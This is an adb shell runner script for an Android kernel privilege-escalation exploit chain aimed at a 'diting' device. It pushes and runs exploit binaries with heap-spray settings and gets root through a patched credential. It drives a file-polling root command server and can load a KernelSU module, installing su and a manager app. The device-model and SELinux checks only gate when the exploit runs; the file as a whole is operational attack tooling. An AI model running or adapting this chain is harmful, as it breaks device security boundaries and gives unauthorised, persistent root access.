#!/bin/sh
# diting-only runner.  Hard-refuses any other adb serial.
# Usage: run.sh check|leak|full|root|ksu|rootcmd|quitroot|poc [args...]
set -u

if [ -z "${DITING_SERIAL:-}" ]; then
    echo "[-] set DITING_SERIAL to the adb serial of the diting device" >&2
    echo "    e.g. DITING_SERIAL=0123456789ABCDEF sh run.sh check" >&2
    exit 2
fi
SERIAL=$DITING_SERIAL
ROOT=$(cd "$(dirname "$0")" && pwd)
BUILD="$ROOT/build"
LOGDIR=${DITING_LOGDIR:-$ROOT/logs}
WD=/data/local/tmp/cve99491
RS_CMD=/data/local/tmp/cve99491.cmd
RS_OUT=/data/local/tmp/cve99491.cmd.out
RS_STATUS=/data/local/tmp/cve99491.cmd.status
RS_LOG=/data/local/tmp/cve99491.srv.log
KSU_DELIV=${DITING_KSU_DIR:-$ROOT/../ksu}
KSU_KO_HOST=${DITING_KSU_KO:-$KSU_DELIV/lkm-aarch64-android12-5.10_kernelsu.ko}
KSU_SYMS_HOST=$KSU_DELIV/ko_syms_5.10.246-diting.txt
KSU_LIBKSud_HOST=${DITING_LIBKSUD:-$ROOT/../app/assets/libksud.so}
KSU_APK_HOST=${DITING_KSU_APK:-}
KSU_KO_DEV=/data/local/tmp/ksu-a12.ko
KSU_SYMS_DEV=/data/local/tmp/ko-syms-5.10.246-diting.txt
KSU_LIBKSud_DEV=/data/local/tmp/libksud.so
KSU_APK_DEV=/data/local/tmp/ksu-manager.apk
SPRAY_COUNT=${DITING_SPRAY:-8192}
SPREAD_MS=${DITING_SPREAD_MS:-600}
TS=$(date +%Y%m%d-%H%M%S)

# Hard safety gate: the selected adb device must report product "diting"
# (checked in main(), before any device command).

mkdir -p "$LOGDIR"
LOG="$LOGDIR/${1:-none}-$TS.log"

require_enforcing() {
    enf=$(timeout 10 adb -s "$SERIAL" shell getenforce 2>/dev/null | tr -d '\r')
    if [ "$enf" != "Enforcing" ]; then
        echo "[-] SELinux is '${enf:-unreachable}'; refusing to run."
        echo "    A permissive leftover makes the setenforce AVC check a no-op"
        echo "    and the traced node is not the setenforce decision. Reboot first."
        return 1
    fi
    return 0
}

require_settled() {
    # A freshly booted device has a different heap/InputReader timing; the
    # reference spray was measured on a settled boot.  Wait for
    # sys.boot_completed=1 and >=60 s uptime before touching the heap.
    out=$(timeout 240 adb -s "$SERIAL" shell 'i=0; while [ "$(getprop sys.boot_completed)" != "1" ] && [ $i -lt 120 ]; do sleep 1; i=$((i+1)); done; u=$(cut -d. -f1 /proc/uptime); while [ "$u" -lt 60 ]; do sleep 2; u=$(cut -d. -f1 /proc/uptime); done; echo "boot=$(getprop sys.boot_completed) uptime=$u"' 2>/dev/null | tr -d '\r')
    echo "[*] settle: ${out:-unreachable}"
    case "$out" in
        *"boot=1"*) return 0 ;;
    esac
    echo "[-] boot not settled; refusing."
    return 1
}

ensure_rs_files() {
    # The in-process server keeps euid/fsuid 0, so it lands in the "other"
    # class of the 0771 /data/local/tmp directory: it can read/write 0666
    # files but cannot create or unlink directory entries.  Pre-create the
    # channel files as shell, world-writable.  Only call this before starting
    # a server; a live server must keep its paths.
    adb -s "$SERIAL" shell "rm -f $RS_CMD $RS_OUT $RS_STATUS $RS_LOG; \
        touch $RS_CMD $RS_OUT $RS_STATUS $RS_LOG; \
        chmod 666 $RS_CMD $RS_OUT $RS_STATUS $RS_LOG" >/dev/null 2>&1 || true
}

clear_status() {
    # Clear in place; do not unlink (the server polls the same inode).
    adb -s "$SERIAL" shell ": > $RS_OUT; : > $RS_STATUS" >/dev/null 2>&1 || true
}

send_one() {
    # $1 = command line to run with the patched euid-0 credential
    printf '%s\n' "$1" > "/tmp/cve99491.cmd.$$"
    clear_status
    if ! adb -s "$SERIAL" push "/tmp/cve99491.cmd.$$" "$RS_CMD.tmp" >/dev/null; then
        rm -f "/tmp/cve99491.cmd.$$"
        echo "[-] push of command failed"
        return 1
    fi
    rm -f "/tmp/cve99491.cmd.$$"
    # Write the pre-created file in place (same inode) instead of mv; the
    # server opens that path on every poll.
    if ! adb -s "$SERIAL" shell "cat $RS_CMD.tmp > $RS_CMD; \
            rm -f $RS_CMD.tmp" >/dev/null 2>&1; then
        echo "[-] command write failed"
        return 1
    fi
    if ! adb -s "$SERIAL" shell "timeout 15 sh -c 'while [ ! -s $RS_STATUS ]; do sleep 0.1; done'" >/dev/null 2>&1; then
        echo "[-] command timed out waiting for $RS_STATUS"
    fi
    adb -s "$SERIAL" shell "echo '---- cmd'; cat $RS_CMD 2>/dev/null; \
        echo '---- output'; cat $RS_OUT 2>/dev/null; \
        echo '---- status'; cat $RS_STATUS 2>/dev/null"
    adb -s "$SERIAL" shell ": > $RS_STATUS" >/dev/null 2>&1 || true
}

main() {
    stage="${1:-}"
    [ $# -gt 0 ] && shift

    state=$(adb -s "$SERIAL" get-state 2>/dev/null || true)
    if [ "$state" != "device" ]; then
        echo "[-] diting ($SERIAL) is not in 'device' state (got: ${state:-none})"
        return 1
    fi
    prod=$(timeout 10 adb -s "$SERIAL" shell getprop ro.product.device 2>/dev/null | tr -d '\r')
    if [ "$prod" != "diting" ]; then
        echo "[-] $SERIAL reports '${prod:-unreachable}', not diting; refusing." >&2
        return 1
    fi
    adb -s "$SERIAL" shell mkdir -p "$WD"

    case "$stage" in
    check)
        echo "== id/getenforce"; adb -s "$SERIAL" shell 'id; getenforce'
        echo "== auxv hwcap2"
        adb -s "$SERIAL" shell 'od -An -tx8 /proc/self/auxv | head -20'
        echo "== tracefs"
        adb -s "$SERIAL" shell 'ls -l /sys/kernel/tracing/tracing_on \
            /sys/kernel/tracing/events/kmem/rss_stat/trigger \
            /sys/kernel/tracing/per_cpu/cpu0/trace_pipe_raw /dev/uhid'
        ;;
    leak)
        [ -x "$BUILD/exp" ] || { echo "[-] run build.sh first"; return 1; }
        adb -s "$SERIAL" push "$BUILD/exp" "$WD/exp" >/dev/null || return 1
        adb -s "$SERIAL" shell chmod 755 "$WD/exp"
        adb -s "$SERIAL" shell "$WD/exp leak --cpu 0"
        echo "leak_rc=$?"
        ;;
    poc)
        [ -x "$BUILD/poc" ] || { echo "[-] run build.sh first"; return 1; }
        adb -s "$SERIAL" push "$BUILD/poc" "$WD/poc" >/dev/null || return 1
        adb -s "$SERIAL" shell chmod 755 "$WD/poc"
        adb -s "$SERIAL" shell "cd $WD; ./poc $*"
        echo "poc_rc=$?"
        ;;
    full)
        [ -x "$BUILD/exp" ] || { echo "[-] run build.sh first"; return 1; }
        require_enforcing || return 1
        require_settled || return 1
        require_enforcing || return 1
        adb -s "$SERIAL" push "$BUILD/exp" "$WD/exp" >/dev/null || return 1
        adb -s "$SERIAL" shell chmod 755 "$WD/exp"
        adb -s "$SERIAL" shell "$WD/exp --spread $SPRAY_COUNT $SPREAD_MS --cpu 0"
        echo "exp_rc=$?"
        enf=$(timeout 10 adb -s "$SERIAL" shell getenforce 2>/dev/null | tr -d '\r')
        echo "post_enforce=$enf"
        if [ "$enf" != "Enforcing" ]; then
            echo "[!] SELinux is not Enforcing after the run; reboot before any retry."
        fi
        echo "== proof files"
        adb -s "$SERIAL" shell 'for f in /data/local/tmp/cve99491.out \
            /data/local/tmp/cve99491.exec.out /data/local/tmp/cve99491.sh.out; do \
            echo "---- $f"; cat "$f" 2>/dev/null || echo "(missing)"; done'
        ;;
    root)
        # Full chain, then run the requested command with the patched cred.
        # The rootserver stays alive (300 s TTL) for further rootcmd use.
        [ -x "$BUILD/exp" ] || { echo "[-] run build.sh first"; return 1; }
        require_enforcing || return 1
        require_settled || return 1
        require_enforcing || return 1
        ensure_rs_files
        adb -s "$SERIAL" push "$BUILD/exp" "$WD/exp" >/dev/null || return 1
        adb -s "$SERIAL" shell chmod 755 "$WD/exp"
        adb -s "$SERIAL" shell "$WD/exp --spread $SPRAY_COUNT $SPREAD_MS --cpu 0"
        echo "exp_rc=$?"
        enf=$(timeout 10 adb -s "$SERIAL" shell getenforce 2>/dev/null | tr -d '\r')
        echo "post_enforce=$enf"
        if [ "$enf" != "Enforcing" ]; then
            echo "[!] SELinux is not Enforcing after the run; reboot before any retry."
        fi
        echo "== root command proof"
        if [ $# -gt 0 ]; then
            send_one "$*"
        else
            send_one "/system/bin/id"
            send_one "/system/bin/getenforce"
        fi
        ;;
    ksu)
        # Full chain with KernelSU late-load: the child runs finit_module on
        # the patched android12-5.10 KO, restores Enforcing, installs ksud and
        # GRANT_ROOT.  The in-process rootserver still comes up afterwards.
        [ -x "$BUILD/exp-ksu" ] || { echo "[-] run build.sh first (exp-ksu)"; return 1; }
        require_enforcing || return 1
        require_settled || return 1
        require_enforcing || return 1
        for f in "$KSU_KO_HOST" "$KSU_SYMS_HOST" "$KSU_LIBKSud_HOST"; do
            [ -f "$f" ] || { echo "[-] missing $f"; return 1; }
        done
        ensure_rs_files
        adb -s "$SERIAL" push "$BUILD/exp-ksu" "$WD/exp-ksu" >/dev/null || return 1
        adb -s "$SERIAL" push "$KSU_KO_HOST" "$KSU_KO_DEV" >/dev/null || return 1
        adb -s "$SERIAL" push "$KSU_SYMS_HOST" "$KSU_SYMS_DEV" >/dev/null || return 1
        adb -s "$SERIAL" push "$KSU_LIBKSud_HOST" "$KSU_LIBKSud_DEV" >/dev/null || return 1
        adb -s "$SERIAL" shell "chmod 755 $WD/exp-ksu; chmod 644 \
            $KSU_KO_DEV $KSU_SYMS_DEV $KSU_LIBKSud_DEV"
        adb -s "$SERIAL" shell "$WD/exp-ksu --spread $SPRAY_COUNT $SPREAD_MS \
            --cpu 0 --syms $KSU_SYMS_DEV"
        echo "exp_ksu_rc=$?"
        enf=$(timeout 10 adb -s "$SERIAL" shell getenforce 2>/dev/null | tr -d '\r')
        echo "post_enforce=$enf"
        if [ "$enf" != "Enforcing" ]; then
            echo "[!] SELinux is not Enforcing after the run; reboot before any retry."
        fi
        echo "== ksu proof"
        # The exp parent prints cve99491.ksu.out/cve99491.out and then
        # unlinks them, so the KSU log is the section above in this run log.
        echo "   (KSU stage output is printed by exp above; proof files unlinked)"
        echo "== module/userspace"
        adb -s "$SERIAL" shell 'grep -i kernelsu /proc/modules 2>/dev/null; \
            ls -l /data/adb/ksud /data/adb/ksu/bin 2>/dev/null'
        echo "== su proof"
        adb -s "$SERIAL" shell 'su -c id 2>&1 || \
            PATH=/data/adb/ksu/bin:$PATH su -c id 2>&1 || \
            /data/adb/ksu/bin/su -c id 2>&1'
        adb -s "$SERIAL" shell 'su -c getenforce 2>&1 || \
            PATH=/data/adb/ksu/bin:$PATH su -c getenforce 2>&1 || \
            /data/adb/ksu/bin/su -c getenforce 2>&1'
        if adb -s "$SERIAL" shell "pm list packages 2>/dev/null" | grep -q "me.weishu.kernelsu"; then
            echo "== manager"
            adb -s "$SERIAL" shell "pm path me.weishu.kernelsu; \
                dumpsys package me.weishu.kernelsu 2>/dev/null | \
                grep -m1 versionName"
        elif [ -f "$KSU_APK_HOST" ]; then
            echo "== manager install"
            if adb -s "$SERIAL" push "$KSU_APK_HOST" "$KSU_APK_DEV" >/dev/null; then
                adb -s "$SERIAL" shell "pm install -r $KSU_APK_DEV" 2>&1 | tail -3
            else
                echo "[-] manager apk push failed"
            fi
        else
            echo "[*] manager apk not found at $KSU_APK_HOST; skipped"
        fi
        ;;
    rootcmd)
        [ $# -gt 0 ] || set -- /system/bin/id
        send_one "$*"
        ;;
    quitroot)
        # Write the pre-created command file in place; the server clears it
        # with ftruncate and exits on "quit" without writing a status file.
        printf 'quit\n' > "/tmp/cve99491.cmd.$$"
        clear_status
        if adb -s "$SERIAL" push "/tmp/cve99491.cmd.$$" "$RS_CMD.tmp" >/dev/null; then
            if adb -s "$SERIAL" shell "cat $RS_CMD.tmp > $RS_CMD; \
                    rm -f $RS_CMD.tmp" >/dev/null 2>&1; then
                echo "[*] quit sent"
            else
                echo "[-] quit write failed"
            fi
        else
            echo "[-] quit push failed"
        fi
        rm -f "/tmp/cve99491.cmd.$$"
        ;;
    *)
        echo "usage: $0 check|leak|full|root|ksu|rootcmd|quitroot|poc [args]" >&2
        return 2
        ;;
    esac
}

main "$@" 2>&1 | tee -a "$LOG"
echo "[log] $LOG"
